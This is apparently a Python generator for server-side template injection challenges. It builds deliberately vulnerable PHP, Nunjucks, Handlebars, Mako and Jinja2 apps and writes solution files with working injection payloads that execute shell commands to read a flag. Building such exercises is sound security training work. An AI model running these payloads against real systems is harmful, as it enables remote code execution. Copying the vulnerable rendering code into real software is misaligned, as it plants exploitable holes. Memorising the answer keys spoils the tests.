"""SSTI emitters (110-114; 109 hand-crafted)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # 110 — Twig (PHP) - emulated with PHP eval-render to keep image small
    def emit_110(s):
        files = {
            "index.php":
            '<?php\n'
            '$tpl = $_GET["t"] ?? "Hello";\n'
            '// VULN: pseudo-Twig — passes input through eval-rendering\n'
            '$rendered = preg_replace_callback("/\\{\\{(.*?)\\}\\}/", function($m){ return eval("return ".$m[1].";"); }, $tpl);\n'
            'echo $rendered;\n',
        }
        d = wp(s, files)
        body = "`curl 'http://localhost:8110/?t={{system(\"cat /flag.txt\")}}'`"
        write(d / "solution.md", sol(s, body))
    D["110"] = emit_110

    # 111 — Nunjucks
    def emit_111(s):
        app = '''const fs=require("fs"), express=require("express"), nj=require("nunjucks");
const app=express();
app.get("/preview",(req,res)=>{
  const t = req.query.t || "Hello";
  // VULN: renders user template
  res.send(nj.renderString(t, {}));
});
app.get("/",(_q,r)=>r.send("/preview?t={{7*7}}"));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        pkg = '{"name":"sx","private":true,"main":"server.js","dependencies":{"express":"^4.19.2","nunjucks":"^3.2.4"}}\n'
        d = we(s, app, pkg=pkg)
        body = ("```\n"
                "/preview?t={{range.constructor(\"return process.mainModule.require(\\\"child_process\\\").execSync(\\\"cat /flag.txt\\\")\")()}}\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["111"] = emit_111

    # 112 — Handlebars (white-box)
    def emit_112(s):
        app = '''const fs=require("fs"), express=require("express"), Handlebars=require("handlebars");
const app=express(); app.use(express.json());
app.post("/render",(req,res)=>{
  const tpl = String(req.body.tpl||"");
  // Insecure: allow any helper / proto access
  const t = Handlebars.compile(tpl, {noEscape:true, strict:false});
  res.send(t({}));
});
app.get("/",(_q,r)=>r.send('POST /render {"tpl":"{{constructor.name}}"}'));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        pkg = '{"name":"sx","private":true,"main":"server.js","dependencies":{"express":"^4.19.2","handlebars":"^4.7.8"}}\n'
        d = we(s, app, pkg=pkg)
        body = "Use prototype-pollution-style payload to escape into Function constructor and run `cat /flag.txt`."
        write(d / "solution.md", sol(s, body))
    D["112"] = emit_112

    # 113 — Mako
    def emit_113(s):
        app = '''from flask import Flask, request
from mako.template import Template
app=Flask(__name__)

@app.route("/report")
def r():
    t = request.args.get("t","Hello ${name}")
    try:
        return Template(t).render(name="user")  # VULN: user-controlled template
    except Exception as e:
        return f"err: {e}", 500

@app.route("/")
def home(): return "/report?t=${...} (Mako; <% import os %> works inside)"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app, reqs="flask==3.0.3\nMako==1.3.5\n")
        body = "`curl --data-urlencode 't=<% import os; x=os.popen(\"cat /flag.txt\").read() %>${x}' -G http://localhost:8113/report`"
        write(d / "solution.md", sol(s, body))
    D["113"] = emit_113

    # 114 — Email subject SSTI (Jinja2)
    def emit_114(s):
        app = '''from flask import Flask, request, render_template_string
app=Flask(__name__)

@app.route("/send", methods=["POST"])
def send():
    subj = request.form.get("subject","Welcome")
    return render_template_string("Subject: " + subj)

@app.route("/")
def home(): return "POST /send subject=...; renders subject through Jinja2"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "POST `subject={{ self.__init__.__globals__['os'].popen('cat /flag.txt').read() }}`."
        write(d / "solution.md", sol(s, body))
    D["114"] = emit_114
